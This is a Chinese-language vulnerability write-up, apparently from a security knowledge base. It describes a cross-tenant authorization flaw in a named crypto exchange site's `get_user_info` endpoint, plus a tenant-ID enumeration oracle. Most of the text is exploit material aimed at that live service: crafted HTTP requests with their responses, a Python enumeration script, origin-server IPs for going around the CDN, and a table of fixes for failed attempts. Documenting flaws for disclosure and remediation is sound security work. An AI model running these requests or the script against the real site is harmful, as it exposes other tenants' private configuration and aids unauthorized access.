# zke.com /fe-co-api/get_user_info：companyId 完全采信 → 跨租户配置读取 + 租户枚举 oracle

## 结论

`GET /fe-co-api/get_user_info` 的 query 参数 `companyId` 被当作本次请求的**租户键**并完全采信：
后端只用 `exchange-token` 判断「是否登录」，**不校验 token 主体所属租户与 `companyId` 是否一致**。

后果两条：

1. **跨租户读取租户级配置**：把 `companyId` 换成他人租户号，返回值中的 `newReturnCaseScale`
   （返佣比例）等字段随之变成该租户的配置值。该字段不在匿名 `public_info` 中，属非公开运营配置。
2. **租户 ID 存在性 oracle**：`code=0` 与 `code=200004 "parameter illegal"` 稳定分叉，
   可判定「该租户存在且启用该配置」。

**边界（重要，别过度声明）**：`companyId` 只影响租户级配置，**不重键** `originUid` 对应的
用户数据（`uid` / `count` / `contractCount` / `agentFlag` / `bonusCoin` 仍按 `originUid` 取）。
因此本条**不放大**同接口既有的 originUid IDOR（见 kb `zke-fe-co-api-get-user-info-originuid-idor`，
该条把 `companyId` 当"必须填本租户"的前置，未覆盖本条的租户切换面）。

## 前置条件

1. 任意普通自注册用户的 `exchange-token`（64 位 hex）。本例主体 `uid=35517373`，所属租户 `1714`。
   令牌即全部会话凭据，**不需要 Cookie**。
2. 请求带 `Origin: https://www.zke.com`。
3. 入口：`www.zke.com` 与 `futuresappapi` 均可，两入口响应逐字节一致；
   直连源站时用 `--resolve` 钉 IP 并保留 `Host`/SNI（源站 `13.113.110.183` / `54.249.91.39`）；
   经 Cloudflare 同样可达。
4. **别打错接口**：`/fe-ex-api/common/user_info` 的 `companyId`（body 与 query）不生效。

## 请求

### ① 基线：本租户

```http
GET /fe-co-api/get_user_info?originUid=35517373&companyId=1714 HTTP/1.1
Host: www.zke.com
exchange-token: <REDACTED>
Origin: https://www.zke.com
```

```
HTTP/2 200
{"code":"0","msg":"Succeeded","data":{"uid":35517373,"count":0,"contractCount":0,
 "returnCaseScale":null,"newReturnCaseScale":0.0,"agentFlag":0,"bonusCoin":"USDT",
 "companyId":1714,...}}
```

### ② 跨租户：只换 companyId

```http
GET /fe-co-api/get_user_info?originUid=35517373&companyId=1006 HTTP/1.1
Host: www.zke.com
exchange-token: <REDACTED>          # 与 ① 同一个 token
Origin: https://www.zke.com
```

```
HTTP/2 200
{"code":"0","data":{"uid":35517373,"newReturnCaseScale":0.02,"companyId":1006,...}}
```

他租户返佣比例 `0.02` 被读出（本租户为 `0.0`）。

### ③ 去用户化：证明是租户级配置

```http
GET /fe-co-api/get_user_info?originUid=99999998&companyId=1006 HTTP/1.1
Host: www.zke.com
exchange-token: <REDACTED>
```

```
HTTP/2 200
{"code":"0","data":{"uid":99999998,"newReturnCaseScale":0.02,"companyId":1006,...}}
```

用一个**不存在**的 uid 仍返回同一个 `0.02` ⇒ 该值来自租户配置，与用户无关。

### ④ 阴性对照：登录门

```http
GET /fe-co-api/get_user_info?originUid=35517373&companyId=1714 HTTP/1.1
Host: www.zke.com
（不带 exchange-token）
```

```
HTTP/2 200
{"code":"10002","msg":"User is not logged in","data":null}
```

### ⑤ 租户枚举 oracle 的三态

| companyId | 响应 | 判读 |
|---|---|---|
| 1714 / 1006 / 1003 / 1 / 1300 / 1620 / 1848 | `{"code":"0",...}` | 租户存在且启用该配置 |
| 1856 / 1243 / 0 / -1 | `{"code":"200004","msg":"parameter illegal","data":null}` | 租户不存在或未启用 |
| `abc` | `{"code":"200002","msg":"系统异常"}` | 非数字入参 |
| `01714` | 等价 `1714` | 前导零被解析，枚举前先归一化 |

### ⑥ 非公开性佐证

```
POST https://appapi.zke.com/common/public_info   （匿名，响应约 514359 字节）
grep -c 'newReturnCaseScale\|returnCaseScale'   → 0
```

匿名可见的 `public_info` 里完全没有这两个字段 ⇒ 上面的读取确属非公开配置。

## 判据

同时满足才成立：

1. 同一 token、同一 `originUid`，仅改 `companyId` 后 `code=0` 且 `newReturnCaseScale`
   变为该租户的值（与本租户基线不同）；
2. 用**不存在的** `originUid` + 同一 `companyId` 仍返回同一配置值（排除"读到别人用户数据"的解释）；
3. 去掉 token → `10002 User is not logged in`（登录门真实存在，不是匿名公开接口）；
4. 匿名 `public_info` 中 grep 不到该字段（证明非公开）。

## 批量/枚举脚本（受控，只读，串行限速）

```python
#!/usr/bin/env python3
# 只读；串行，间隔 >=1s；不要并发压测
import sys, time, json, requests

BASE  = "https://www.zke.com"
TOKEN = "<REDACTED>"      # 任意普通用户 exchange-token
UID   = "35517373"        # 任一存在的 uid（也可用自己的）
H = {"exchange-token": TOKEN, "Origin": BASE, "User-Agent": "Mozilla/5.0"}

def probe(cid):
    r = requests.get(f"{BASE}/fe-co-api/get_user_info",
                     params={"originUid": UID, "companyId": cid},
                     headers=H, timeout=15,
                     proxies={"http": None, "https": None})   # 绕过系统代理
    j = r.json()
    d = j.get("data") or {}
    return {"companyId": cid, "code": j.get("code"),
            "scale": d.get("newReturnCaseScale"), "msg": j.get("msg")}

if __name__ == "__main__":
    for cid in (sys.argv[1:] or ["1714", "1006", "1856", "abc"]):
        print(json.dumps(probe(cid), ensure_ascii=False))
        time.sleep(1.0)
```

判读：`code=="0"` 且 `scale` 与基线不同 → 跨租户配置读取成立；
`code=="200004"` → 租户不存在。

## 失败 / 假阴性常见原因

| 现象 | 原因与处置 |
|---|---|
| `code=10002 User is not logged in` | 没带 `exchange-token` / token 过期。重新登录取新 token |
| `code=100106 User does not exist` | token 拼错或被截断，用完整 64 位 hex |
| 换 `companyId` 后 `newReturnCaseScale` 不变 | 该 `companyId` 租户未启用该配置（回 `200004`），换一个已确认存在的租户号 |
| 返回结果里没有任何 `newReturnCaseScale` 字段 | 打到了 `/fe-ex-api/common/user_info`；本条只对 `/fe-co-api/get_user_info` 成立 |
| `code=200002 系统异常` | 把 companyId 传成了非数字（`abc`），属正常分叉不是失败 |
| 403 / 挑战页 / 空响应 | 走了会缓存或改写的代理；`--noproxy '*'` 直连，必要时 `--resolve` 钉源站 IP 并保留 `Host`/SNI |
| 换 uid 后 count 也变了，误以为放大 | 这是 `originUid` 的既有 IDOR 面；本条的判据必须用**同一 uid**、只变 `companyId` |

## 关联

- 同接口的 originUid 用户数据 IDOR（不同缺陷，勿混）：kb `zke-fe-co-api-get-user-info-originuid-idor`
- 同站点 `/fe-co-api` 缓存欺骗：kb `zke-fe-co-api-semicolon-css-web-cache-deception-anon-user-da`
- 同站点源站直连绕过 CDN：kb `zke-origin-ingress-direct-13.113.110.183-validate control-cloudflare-w`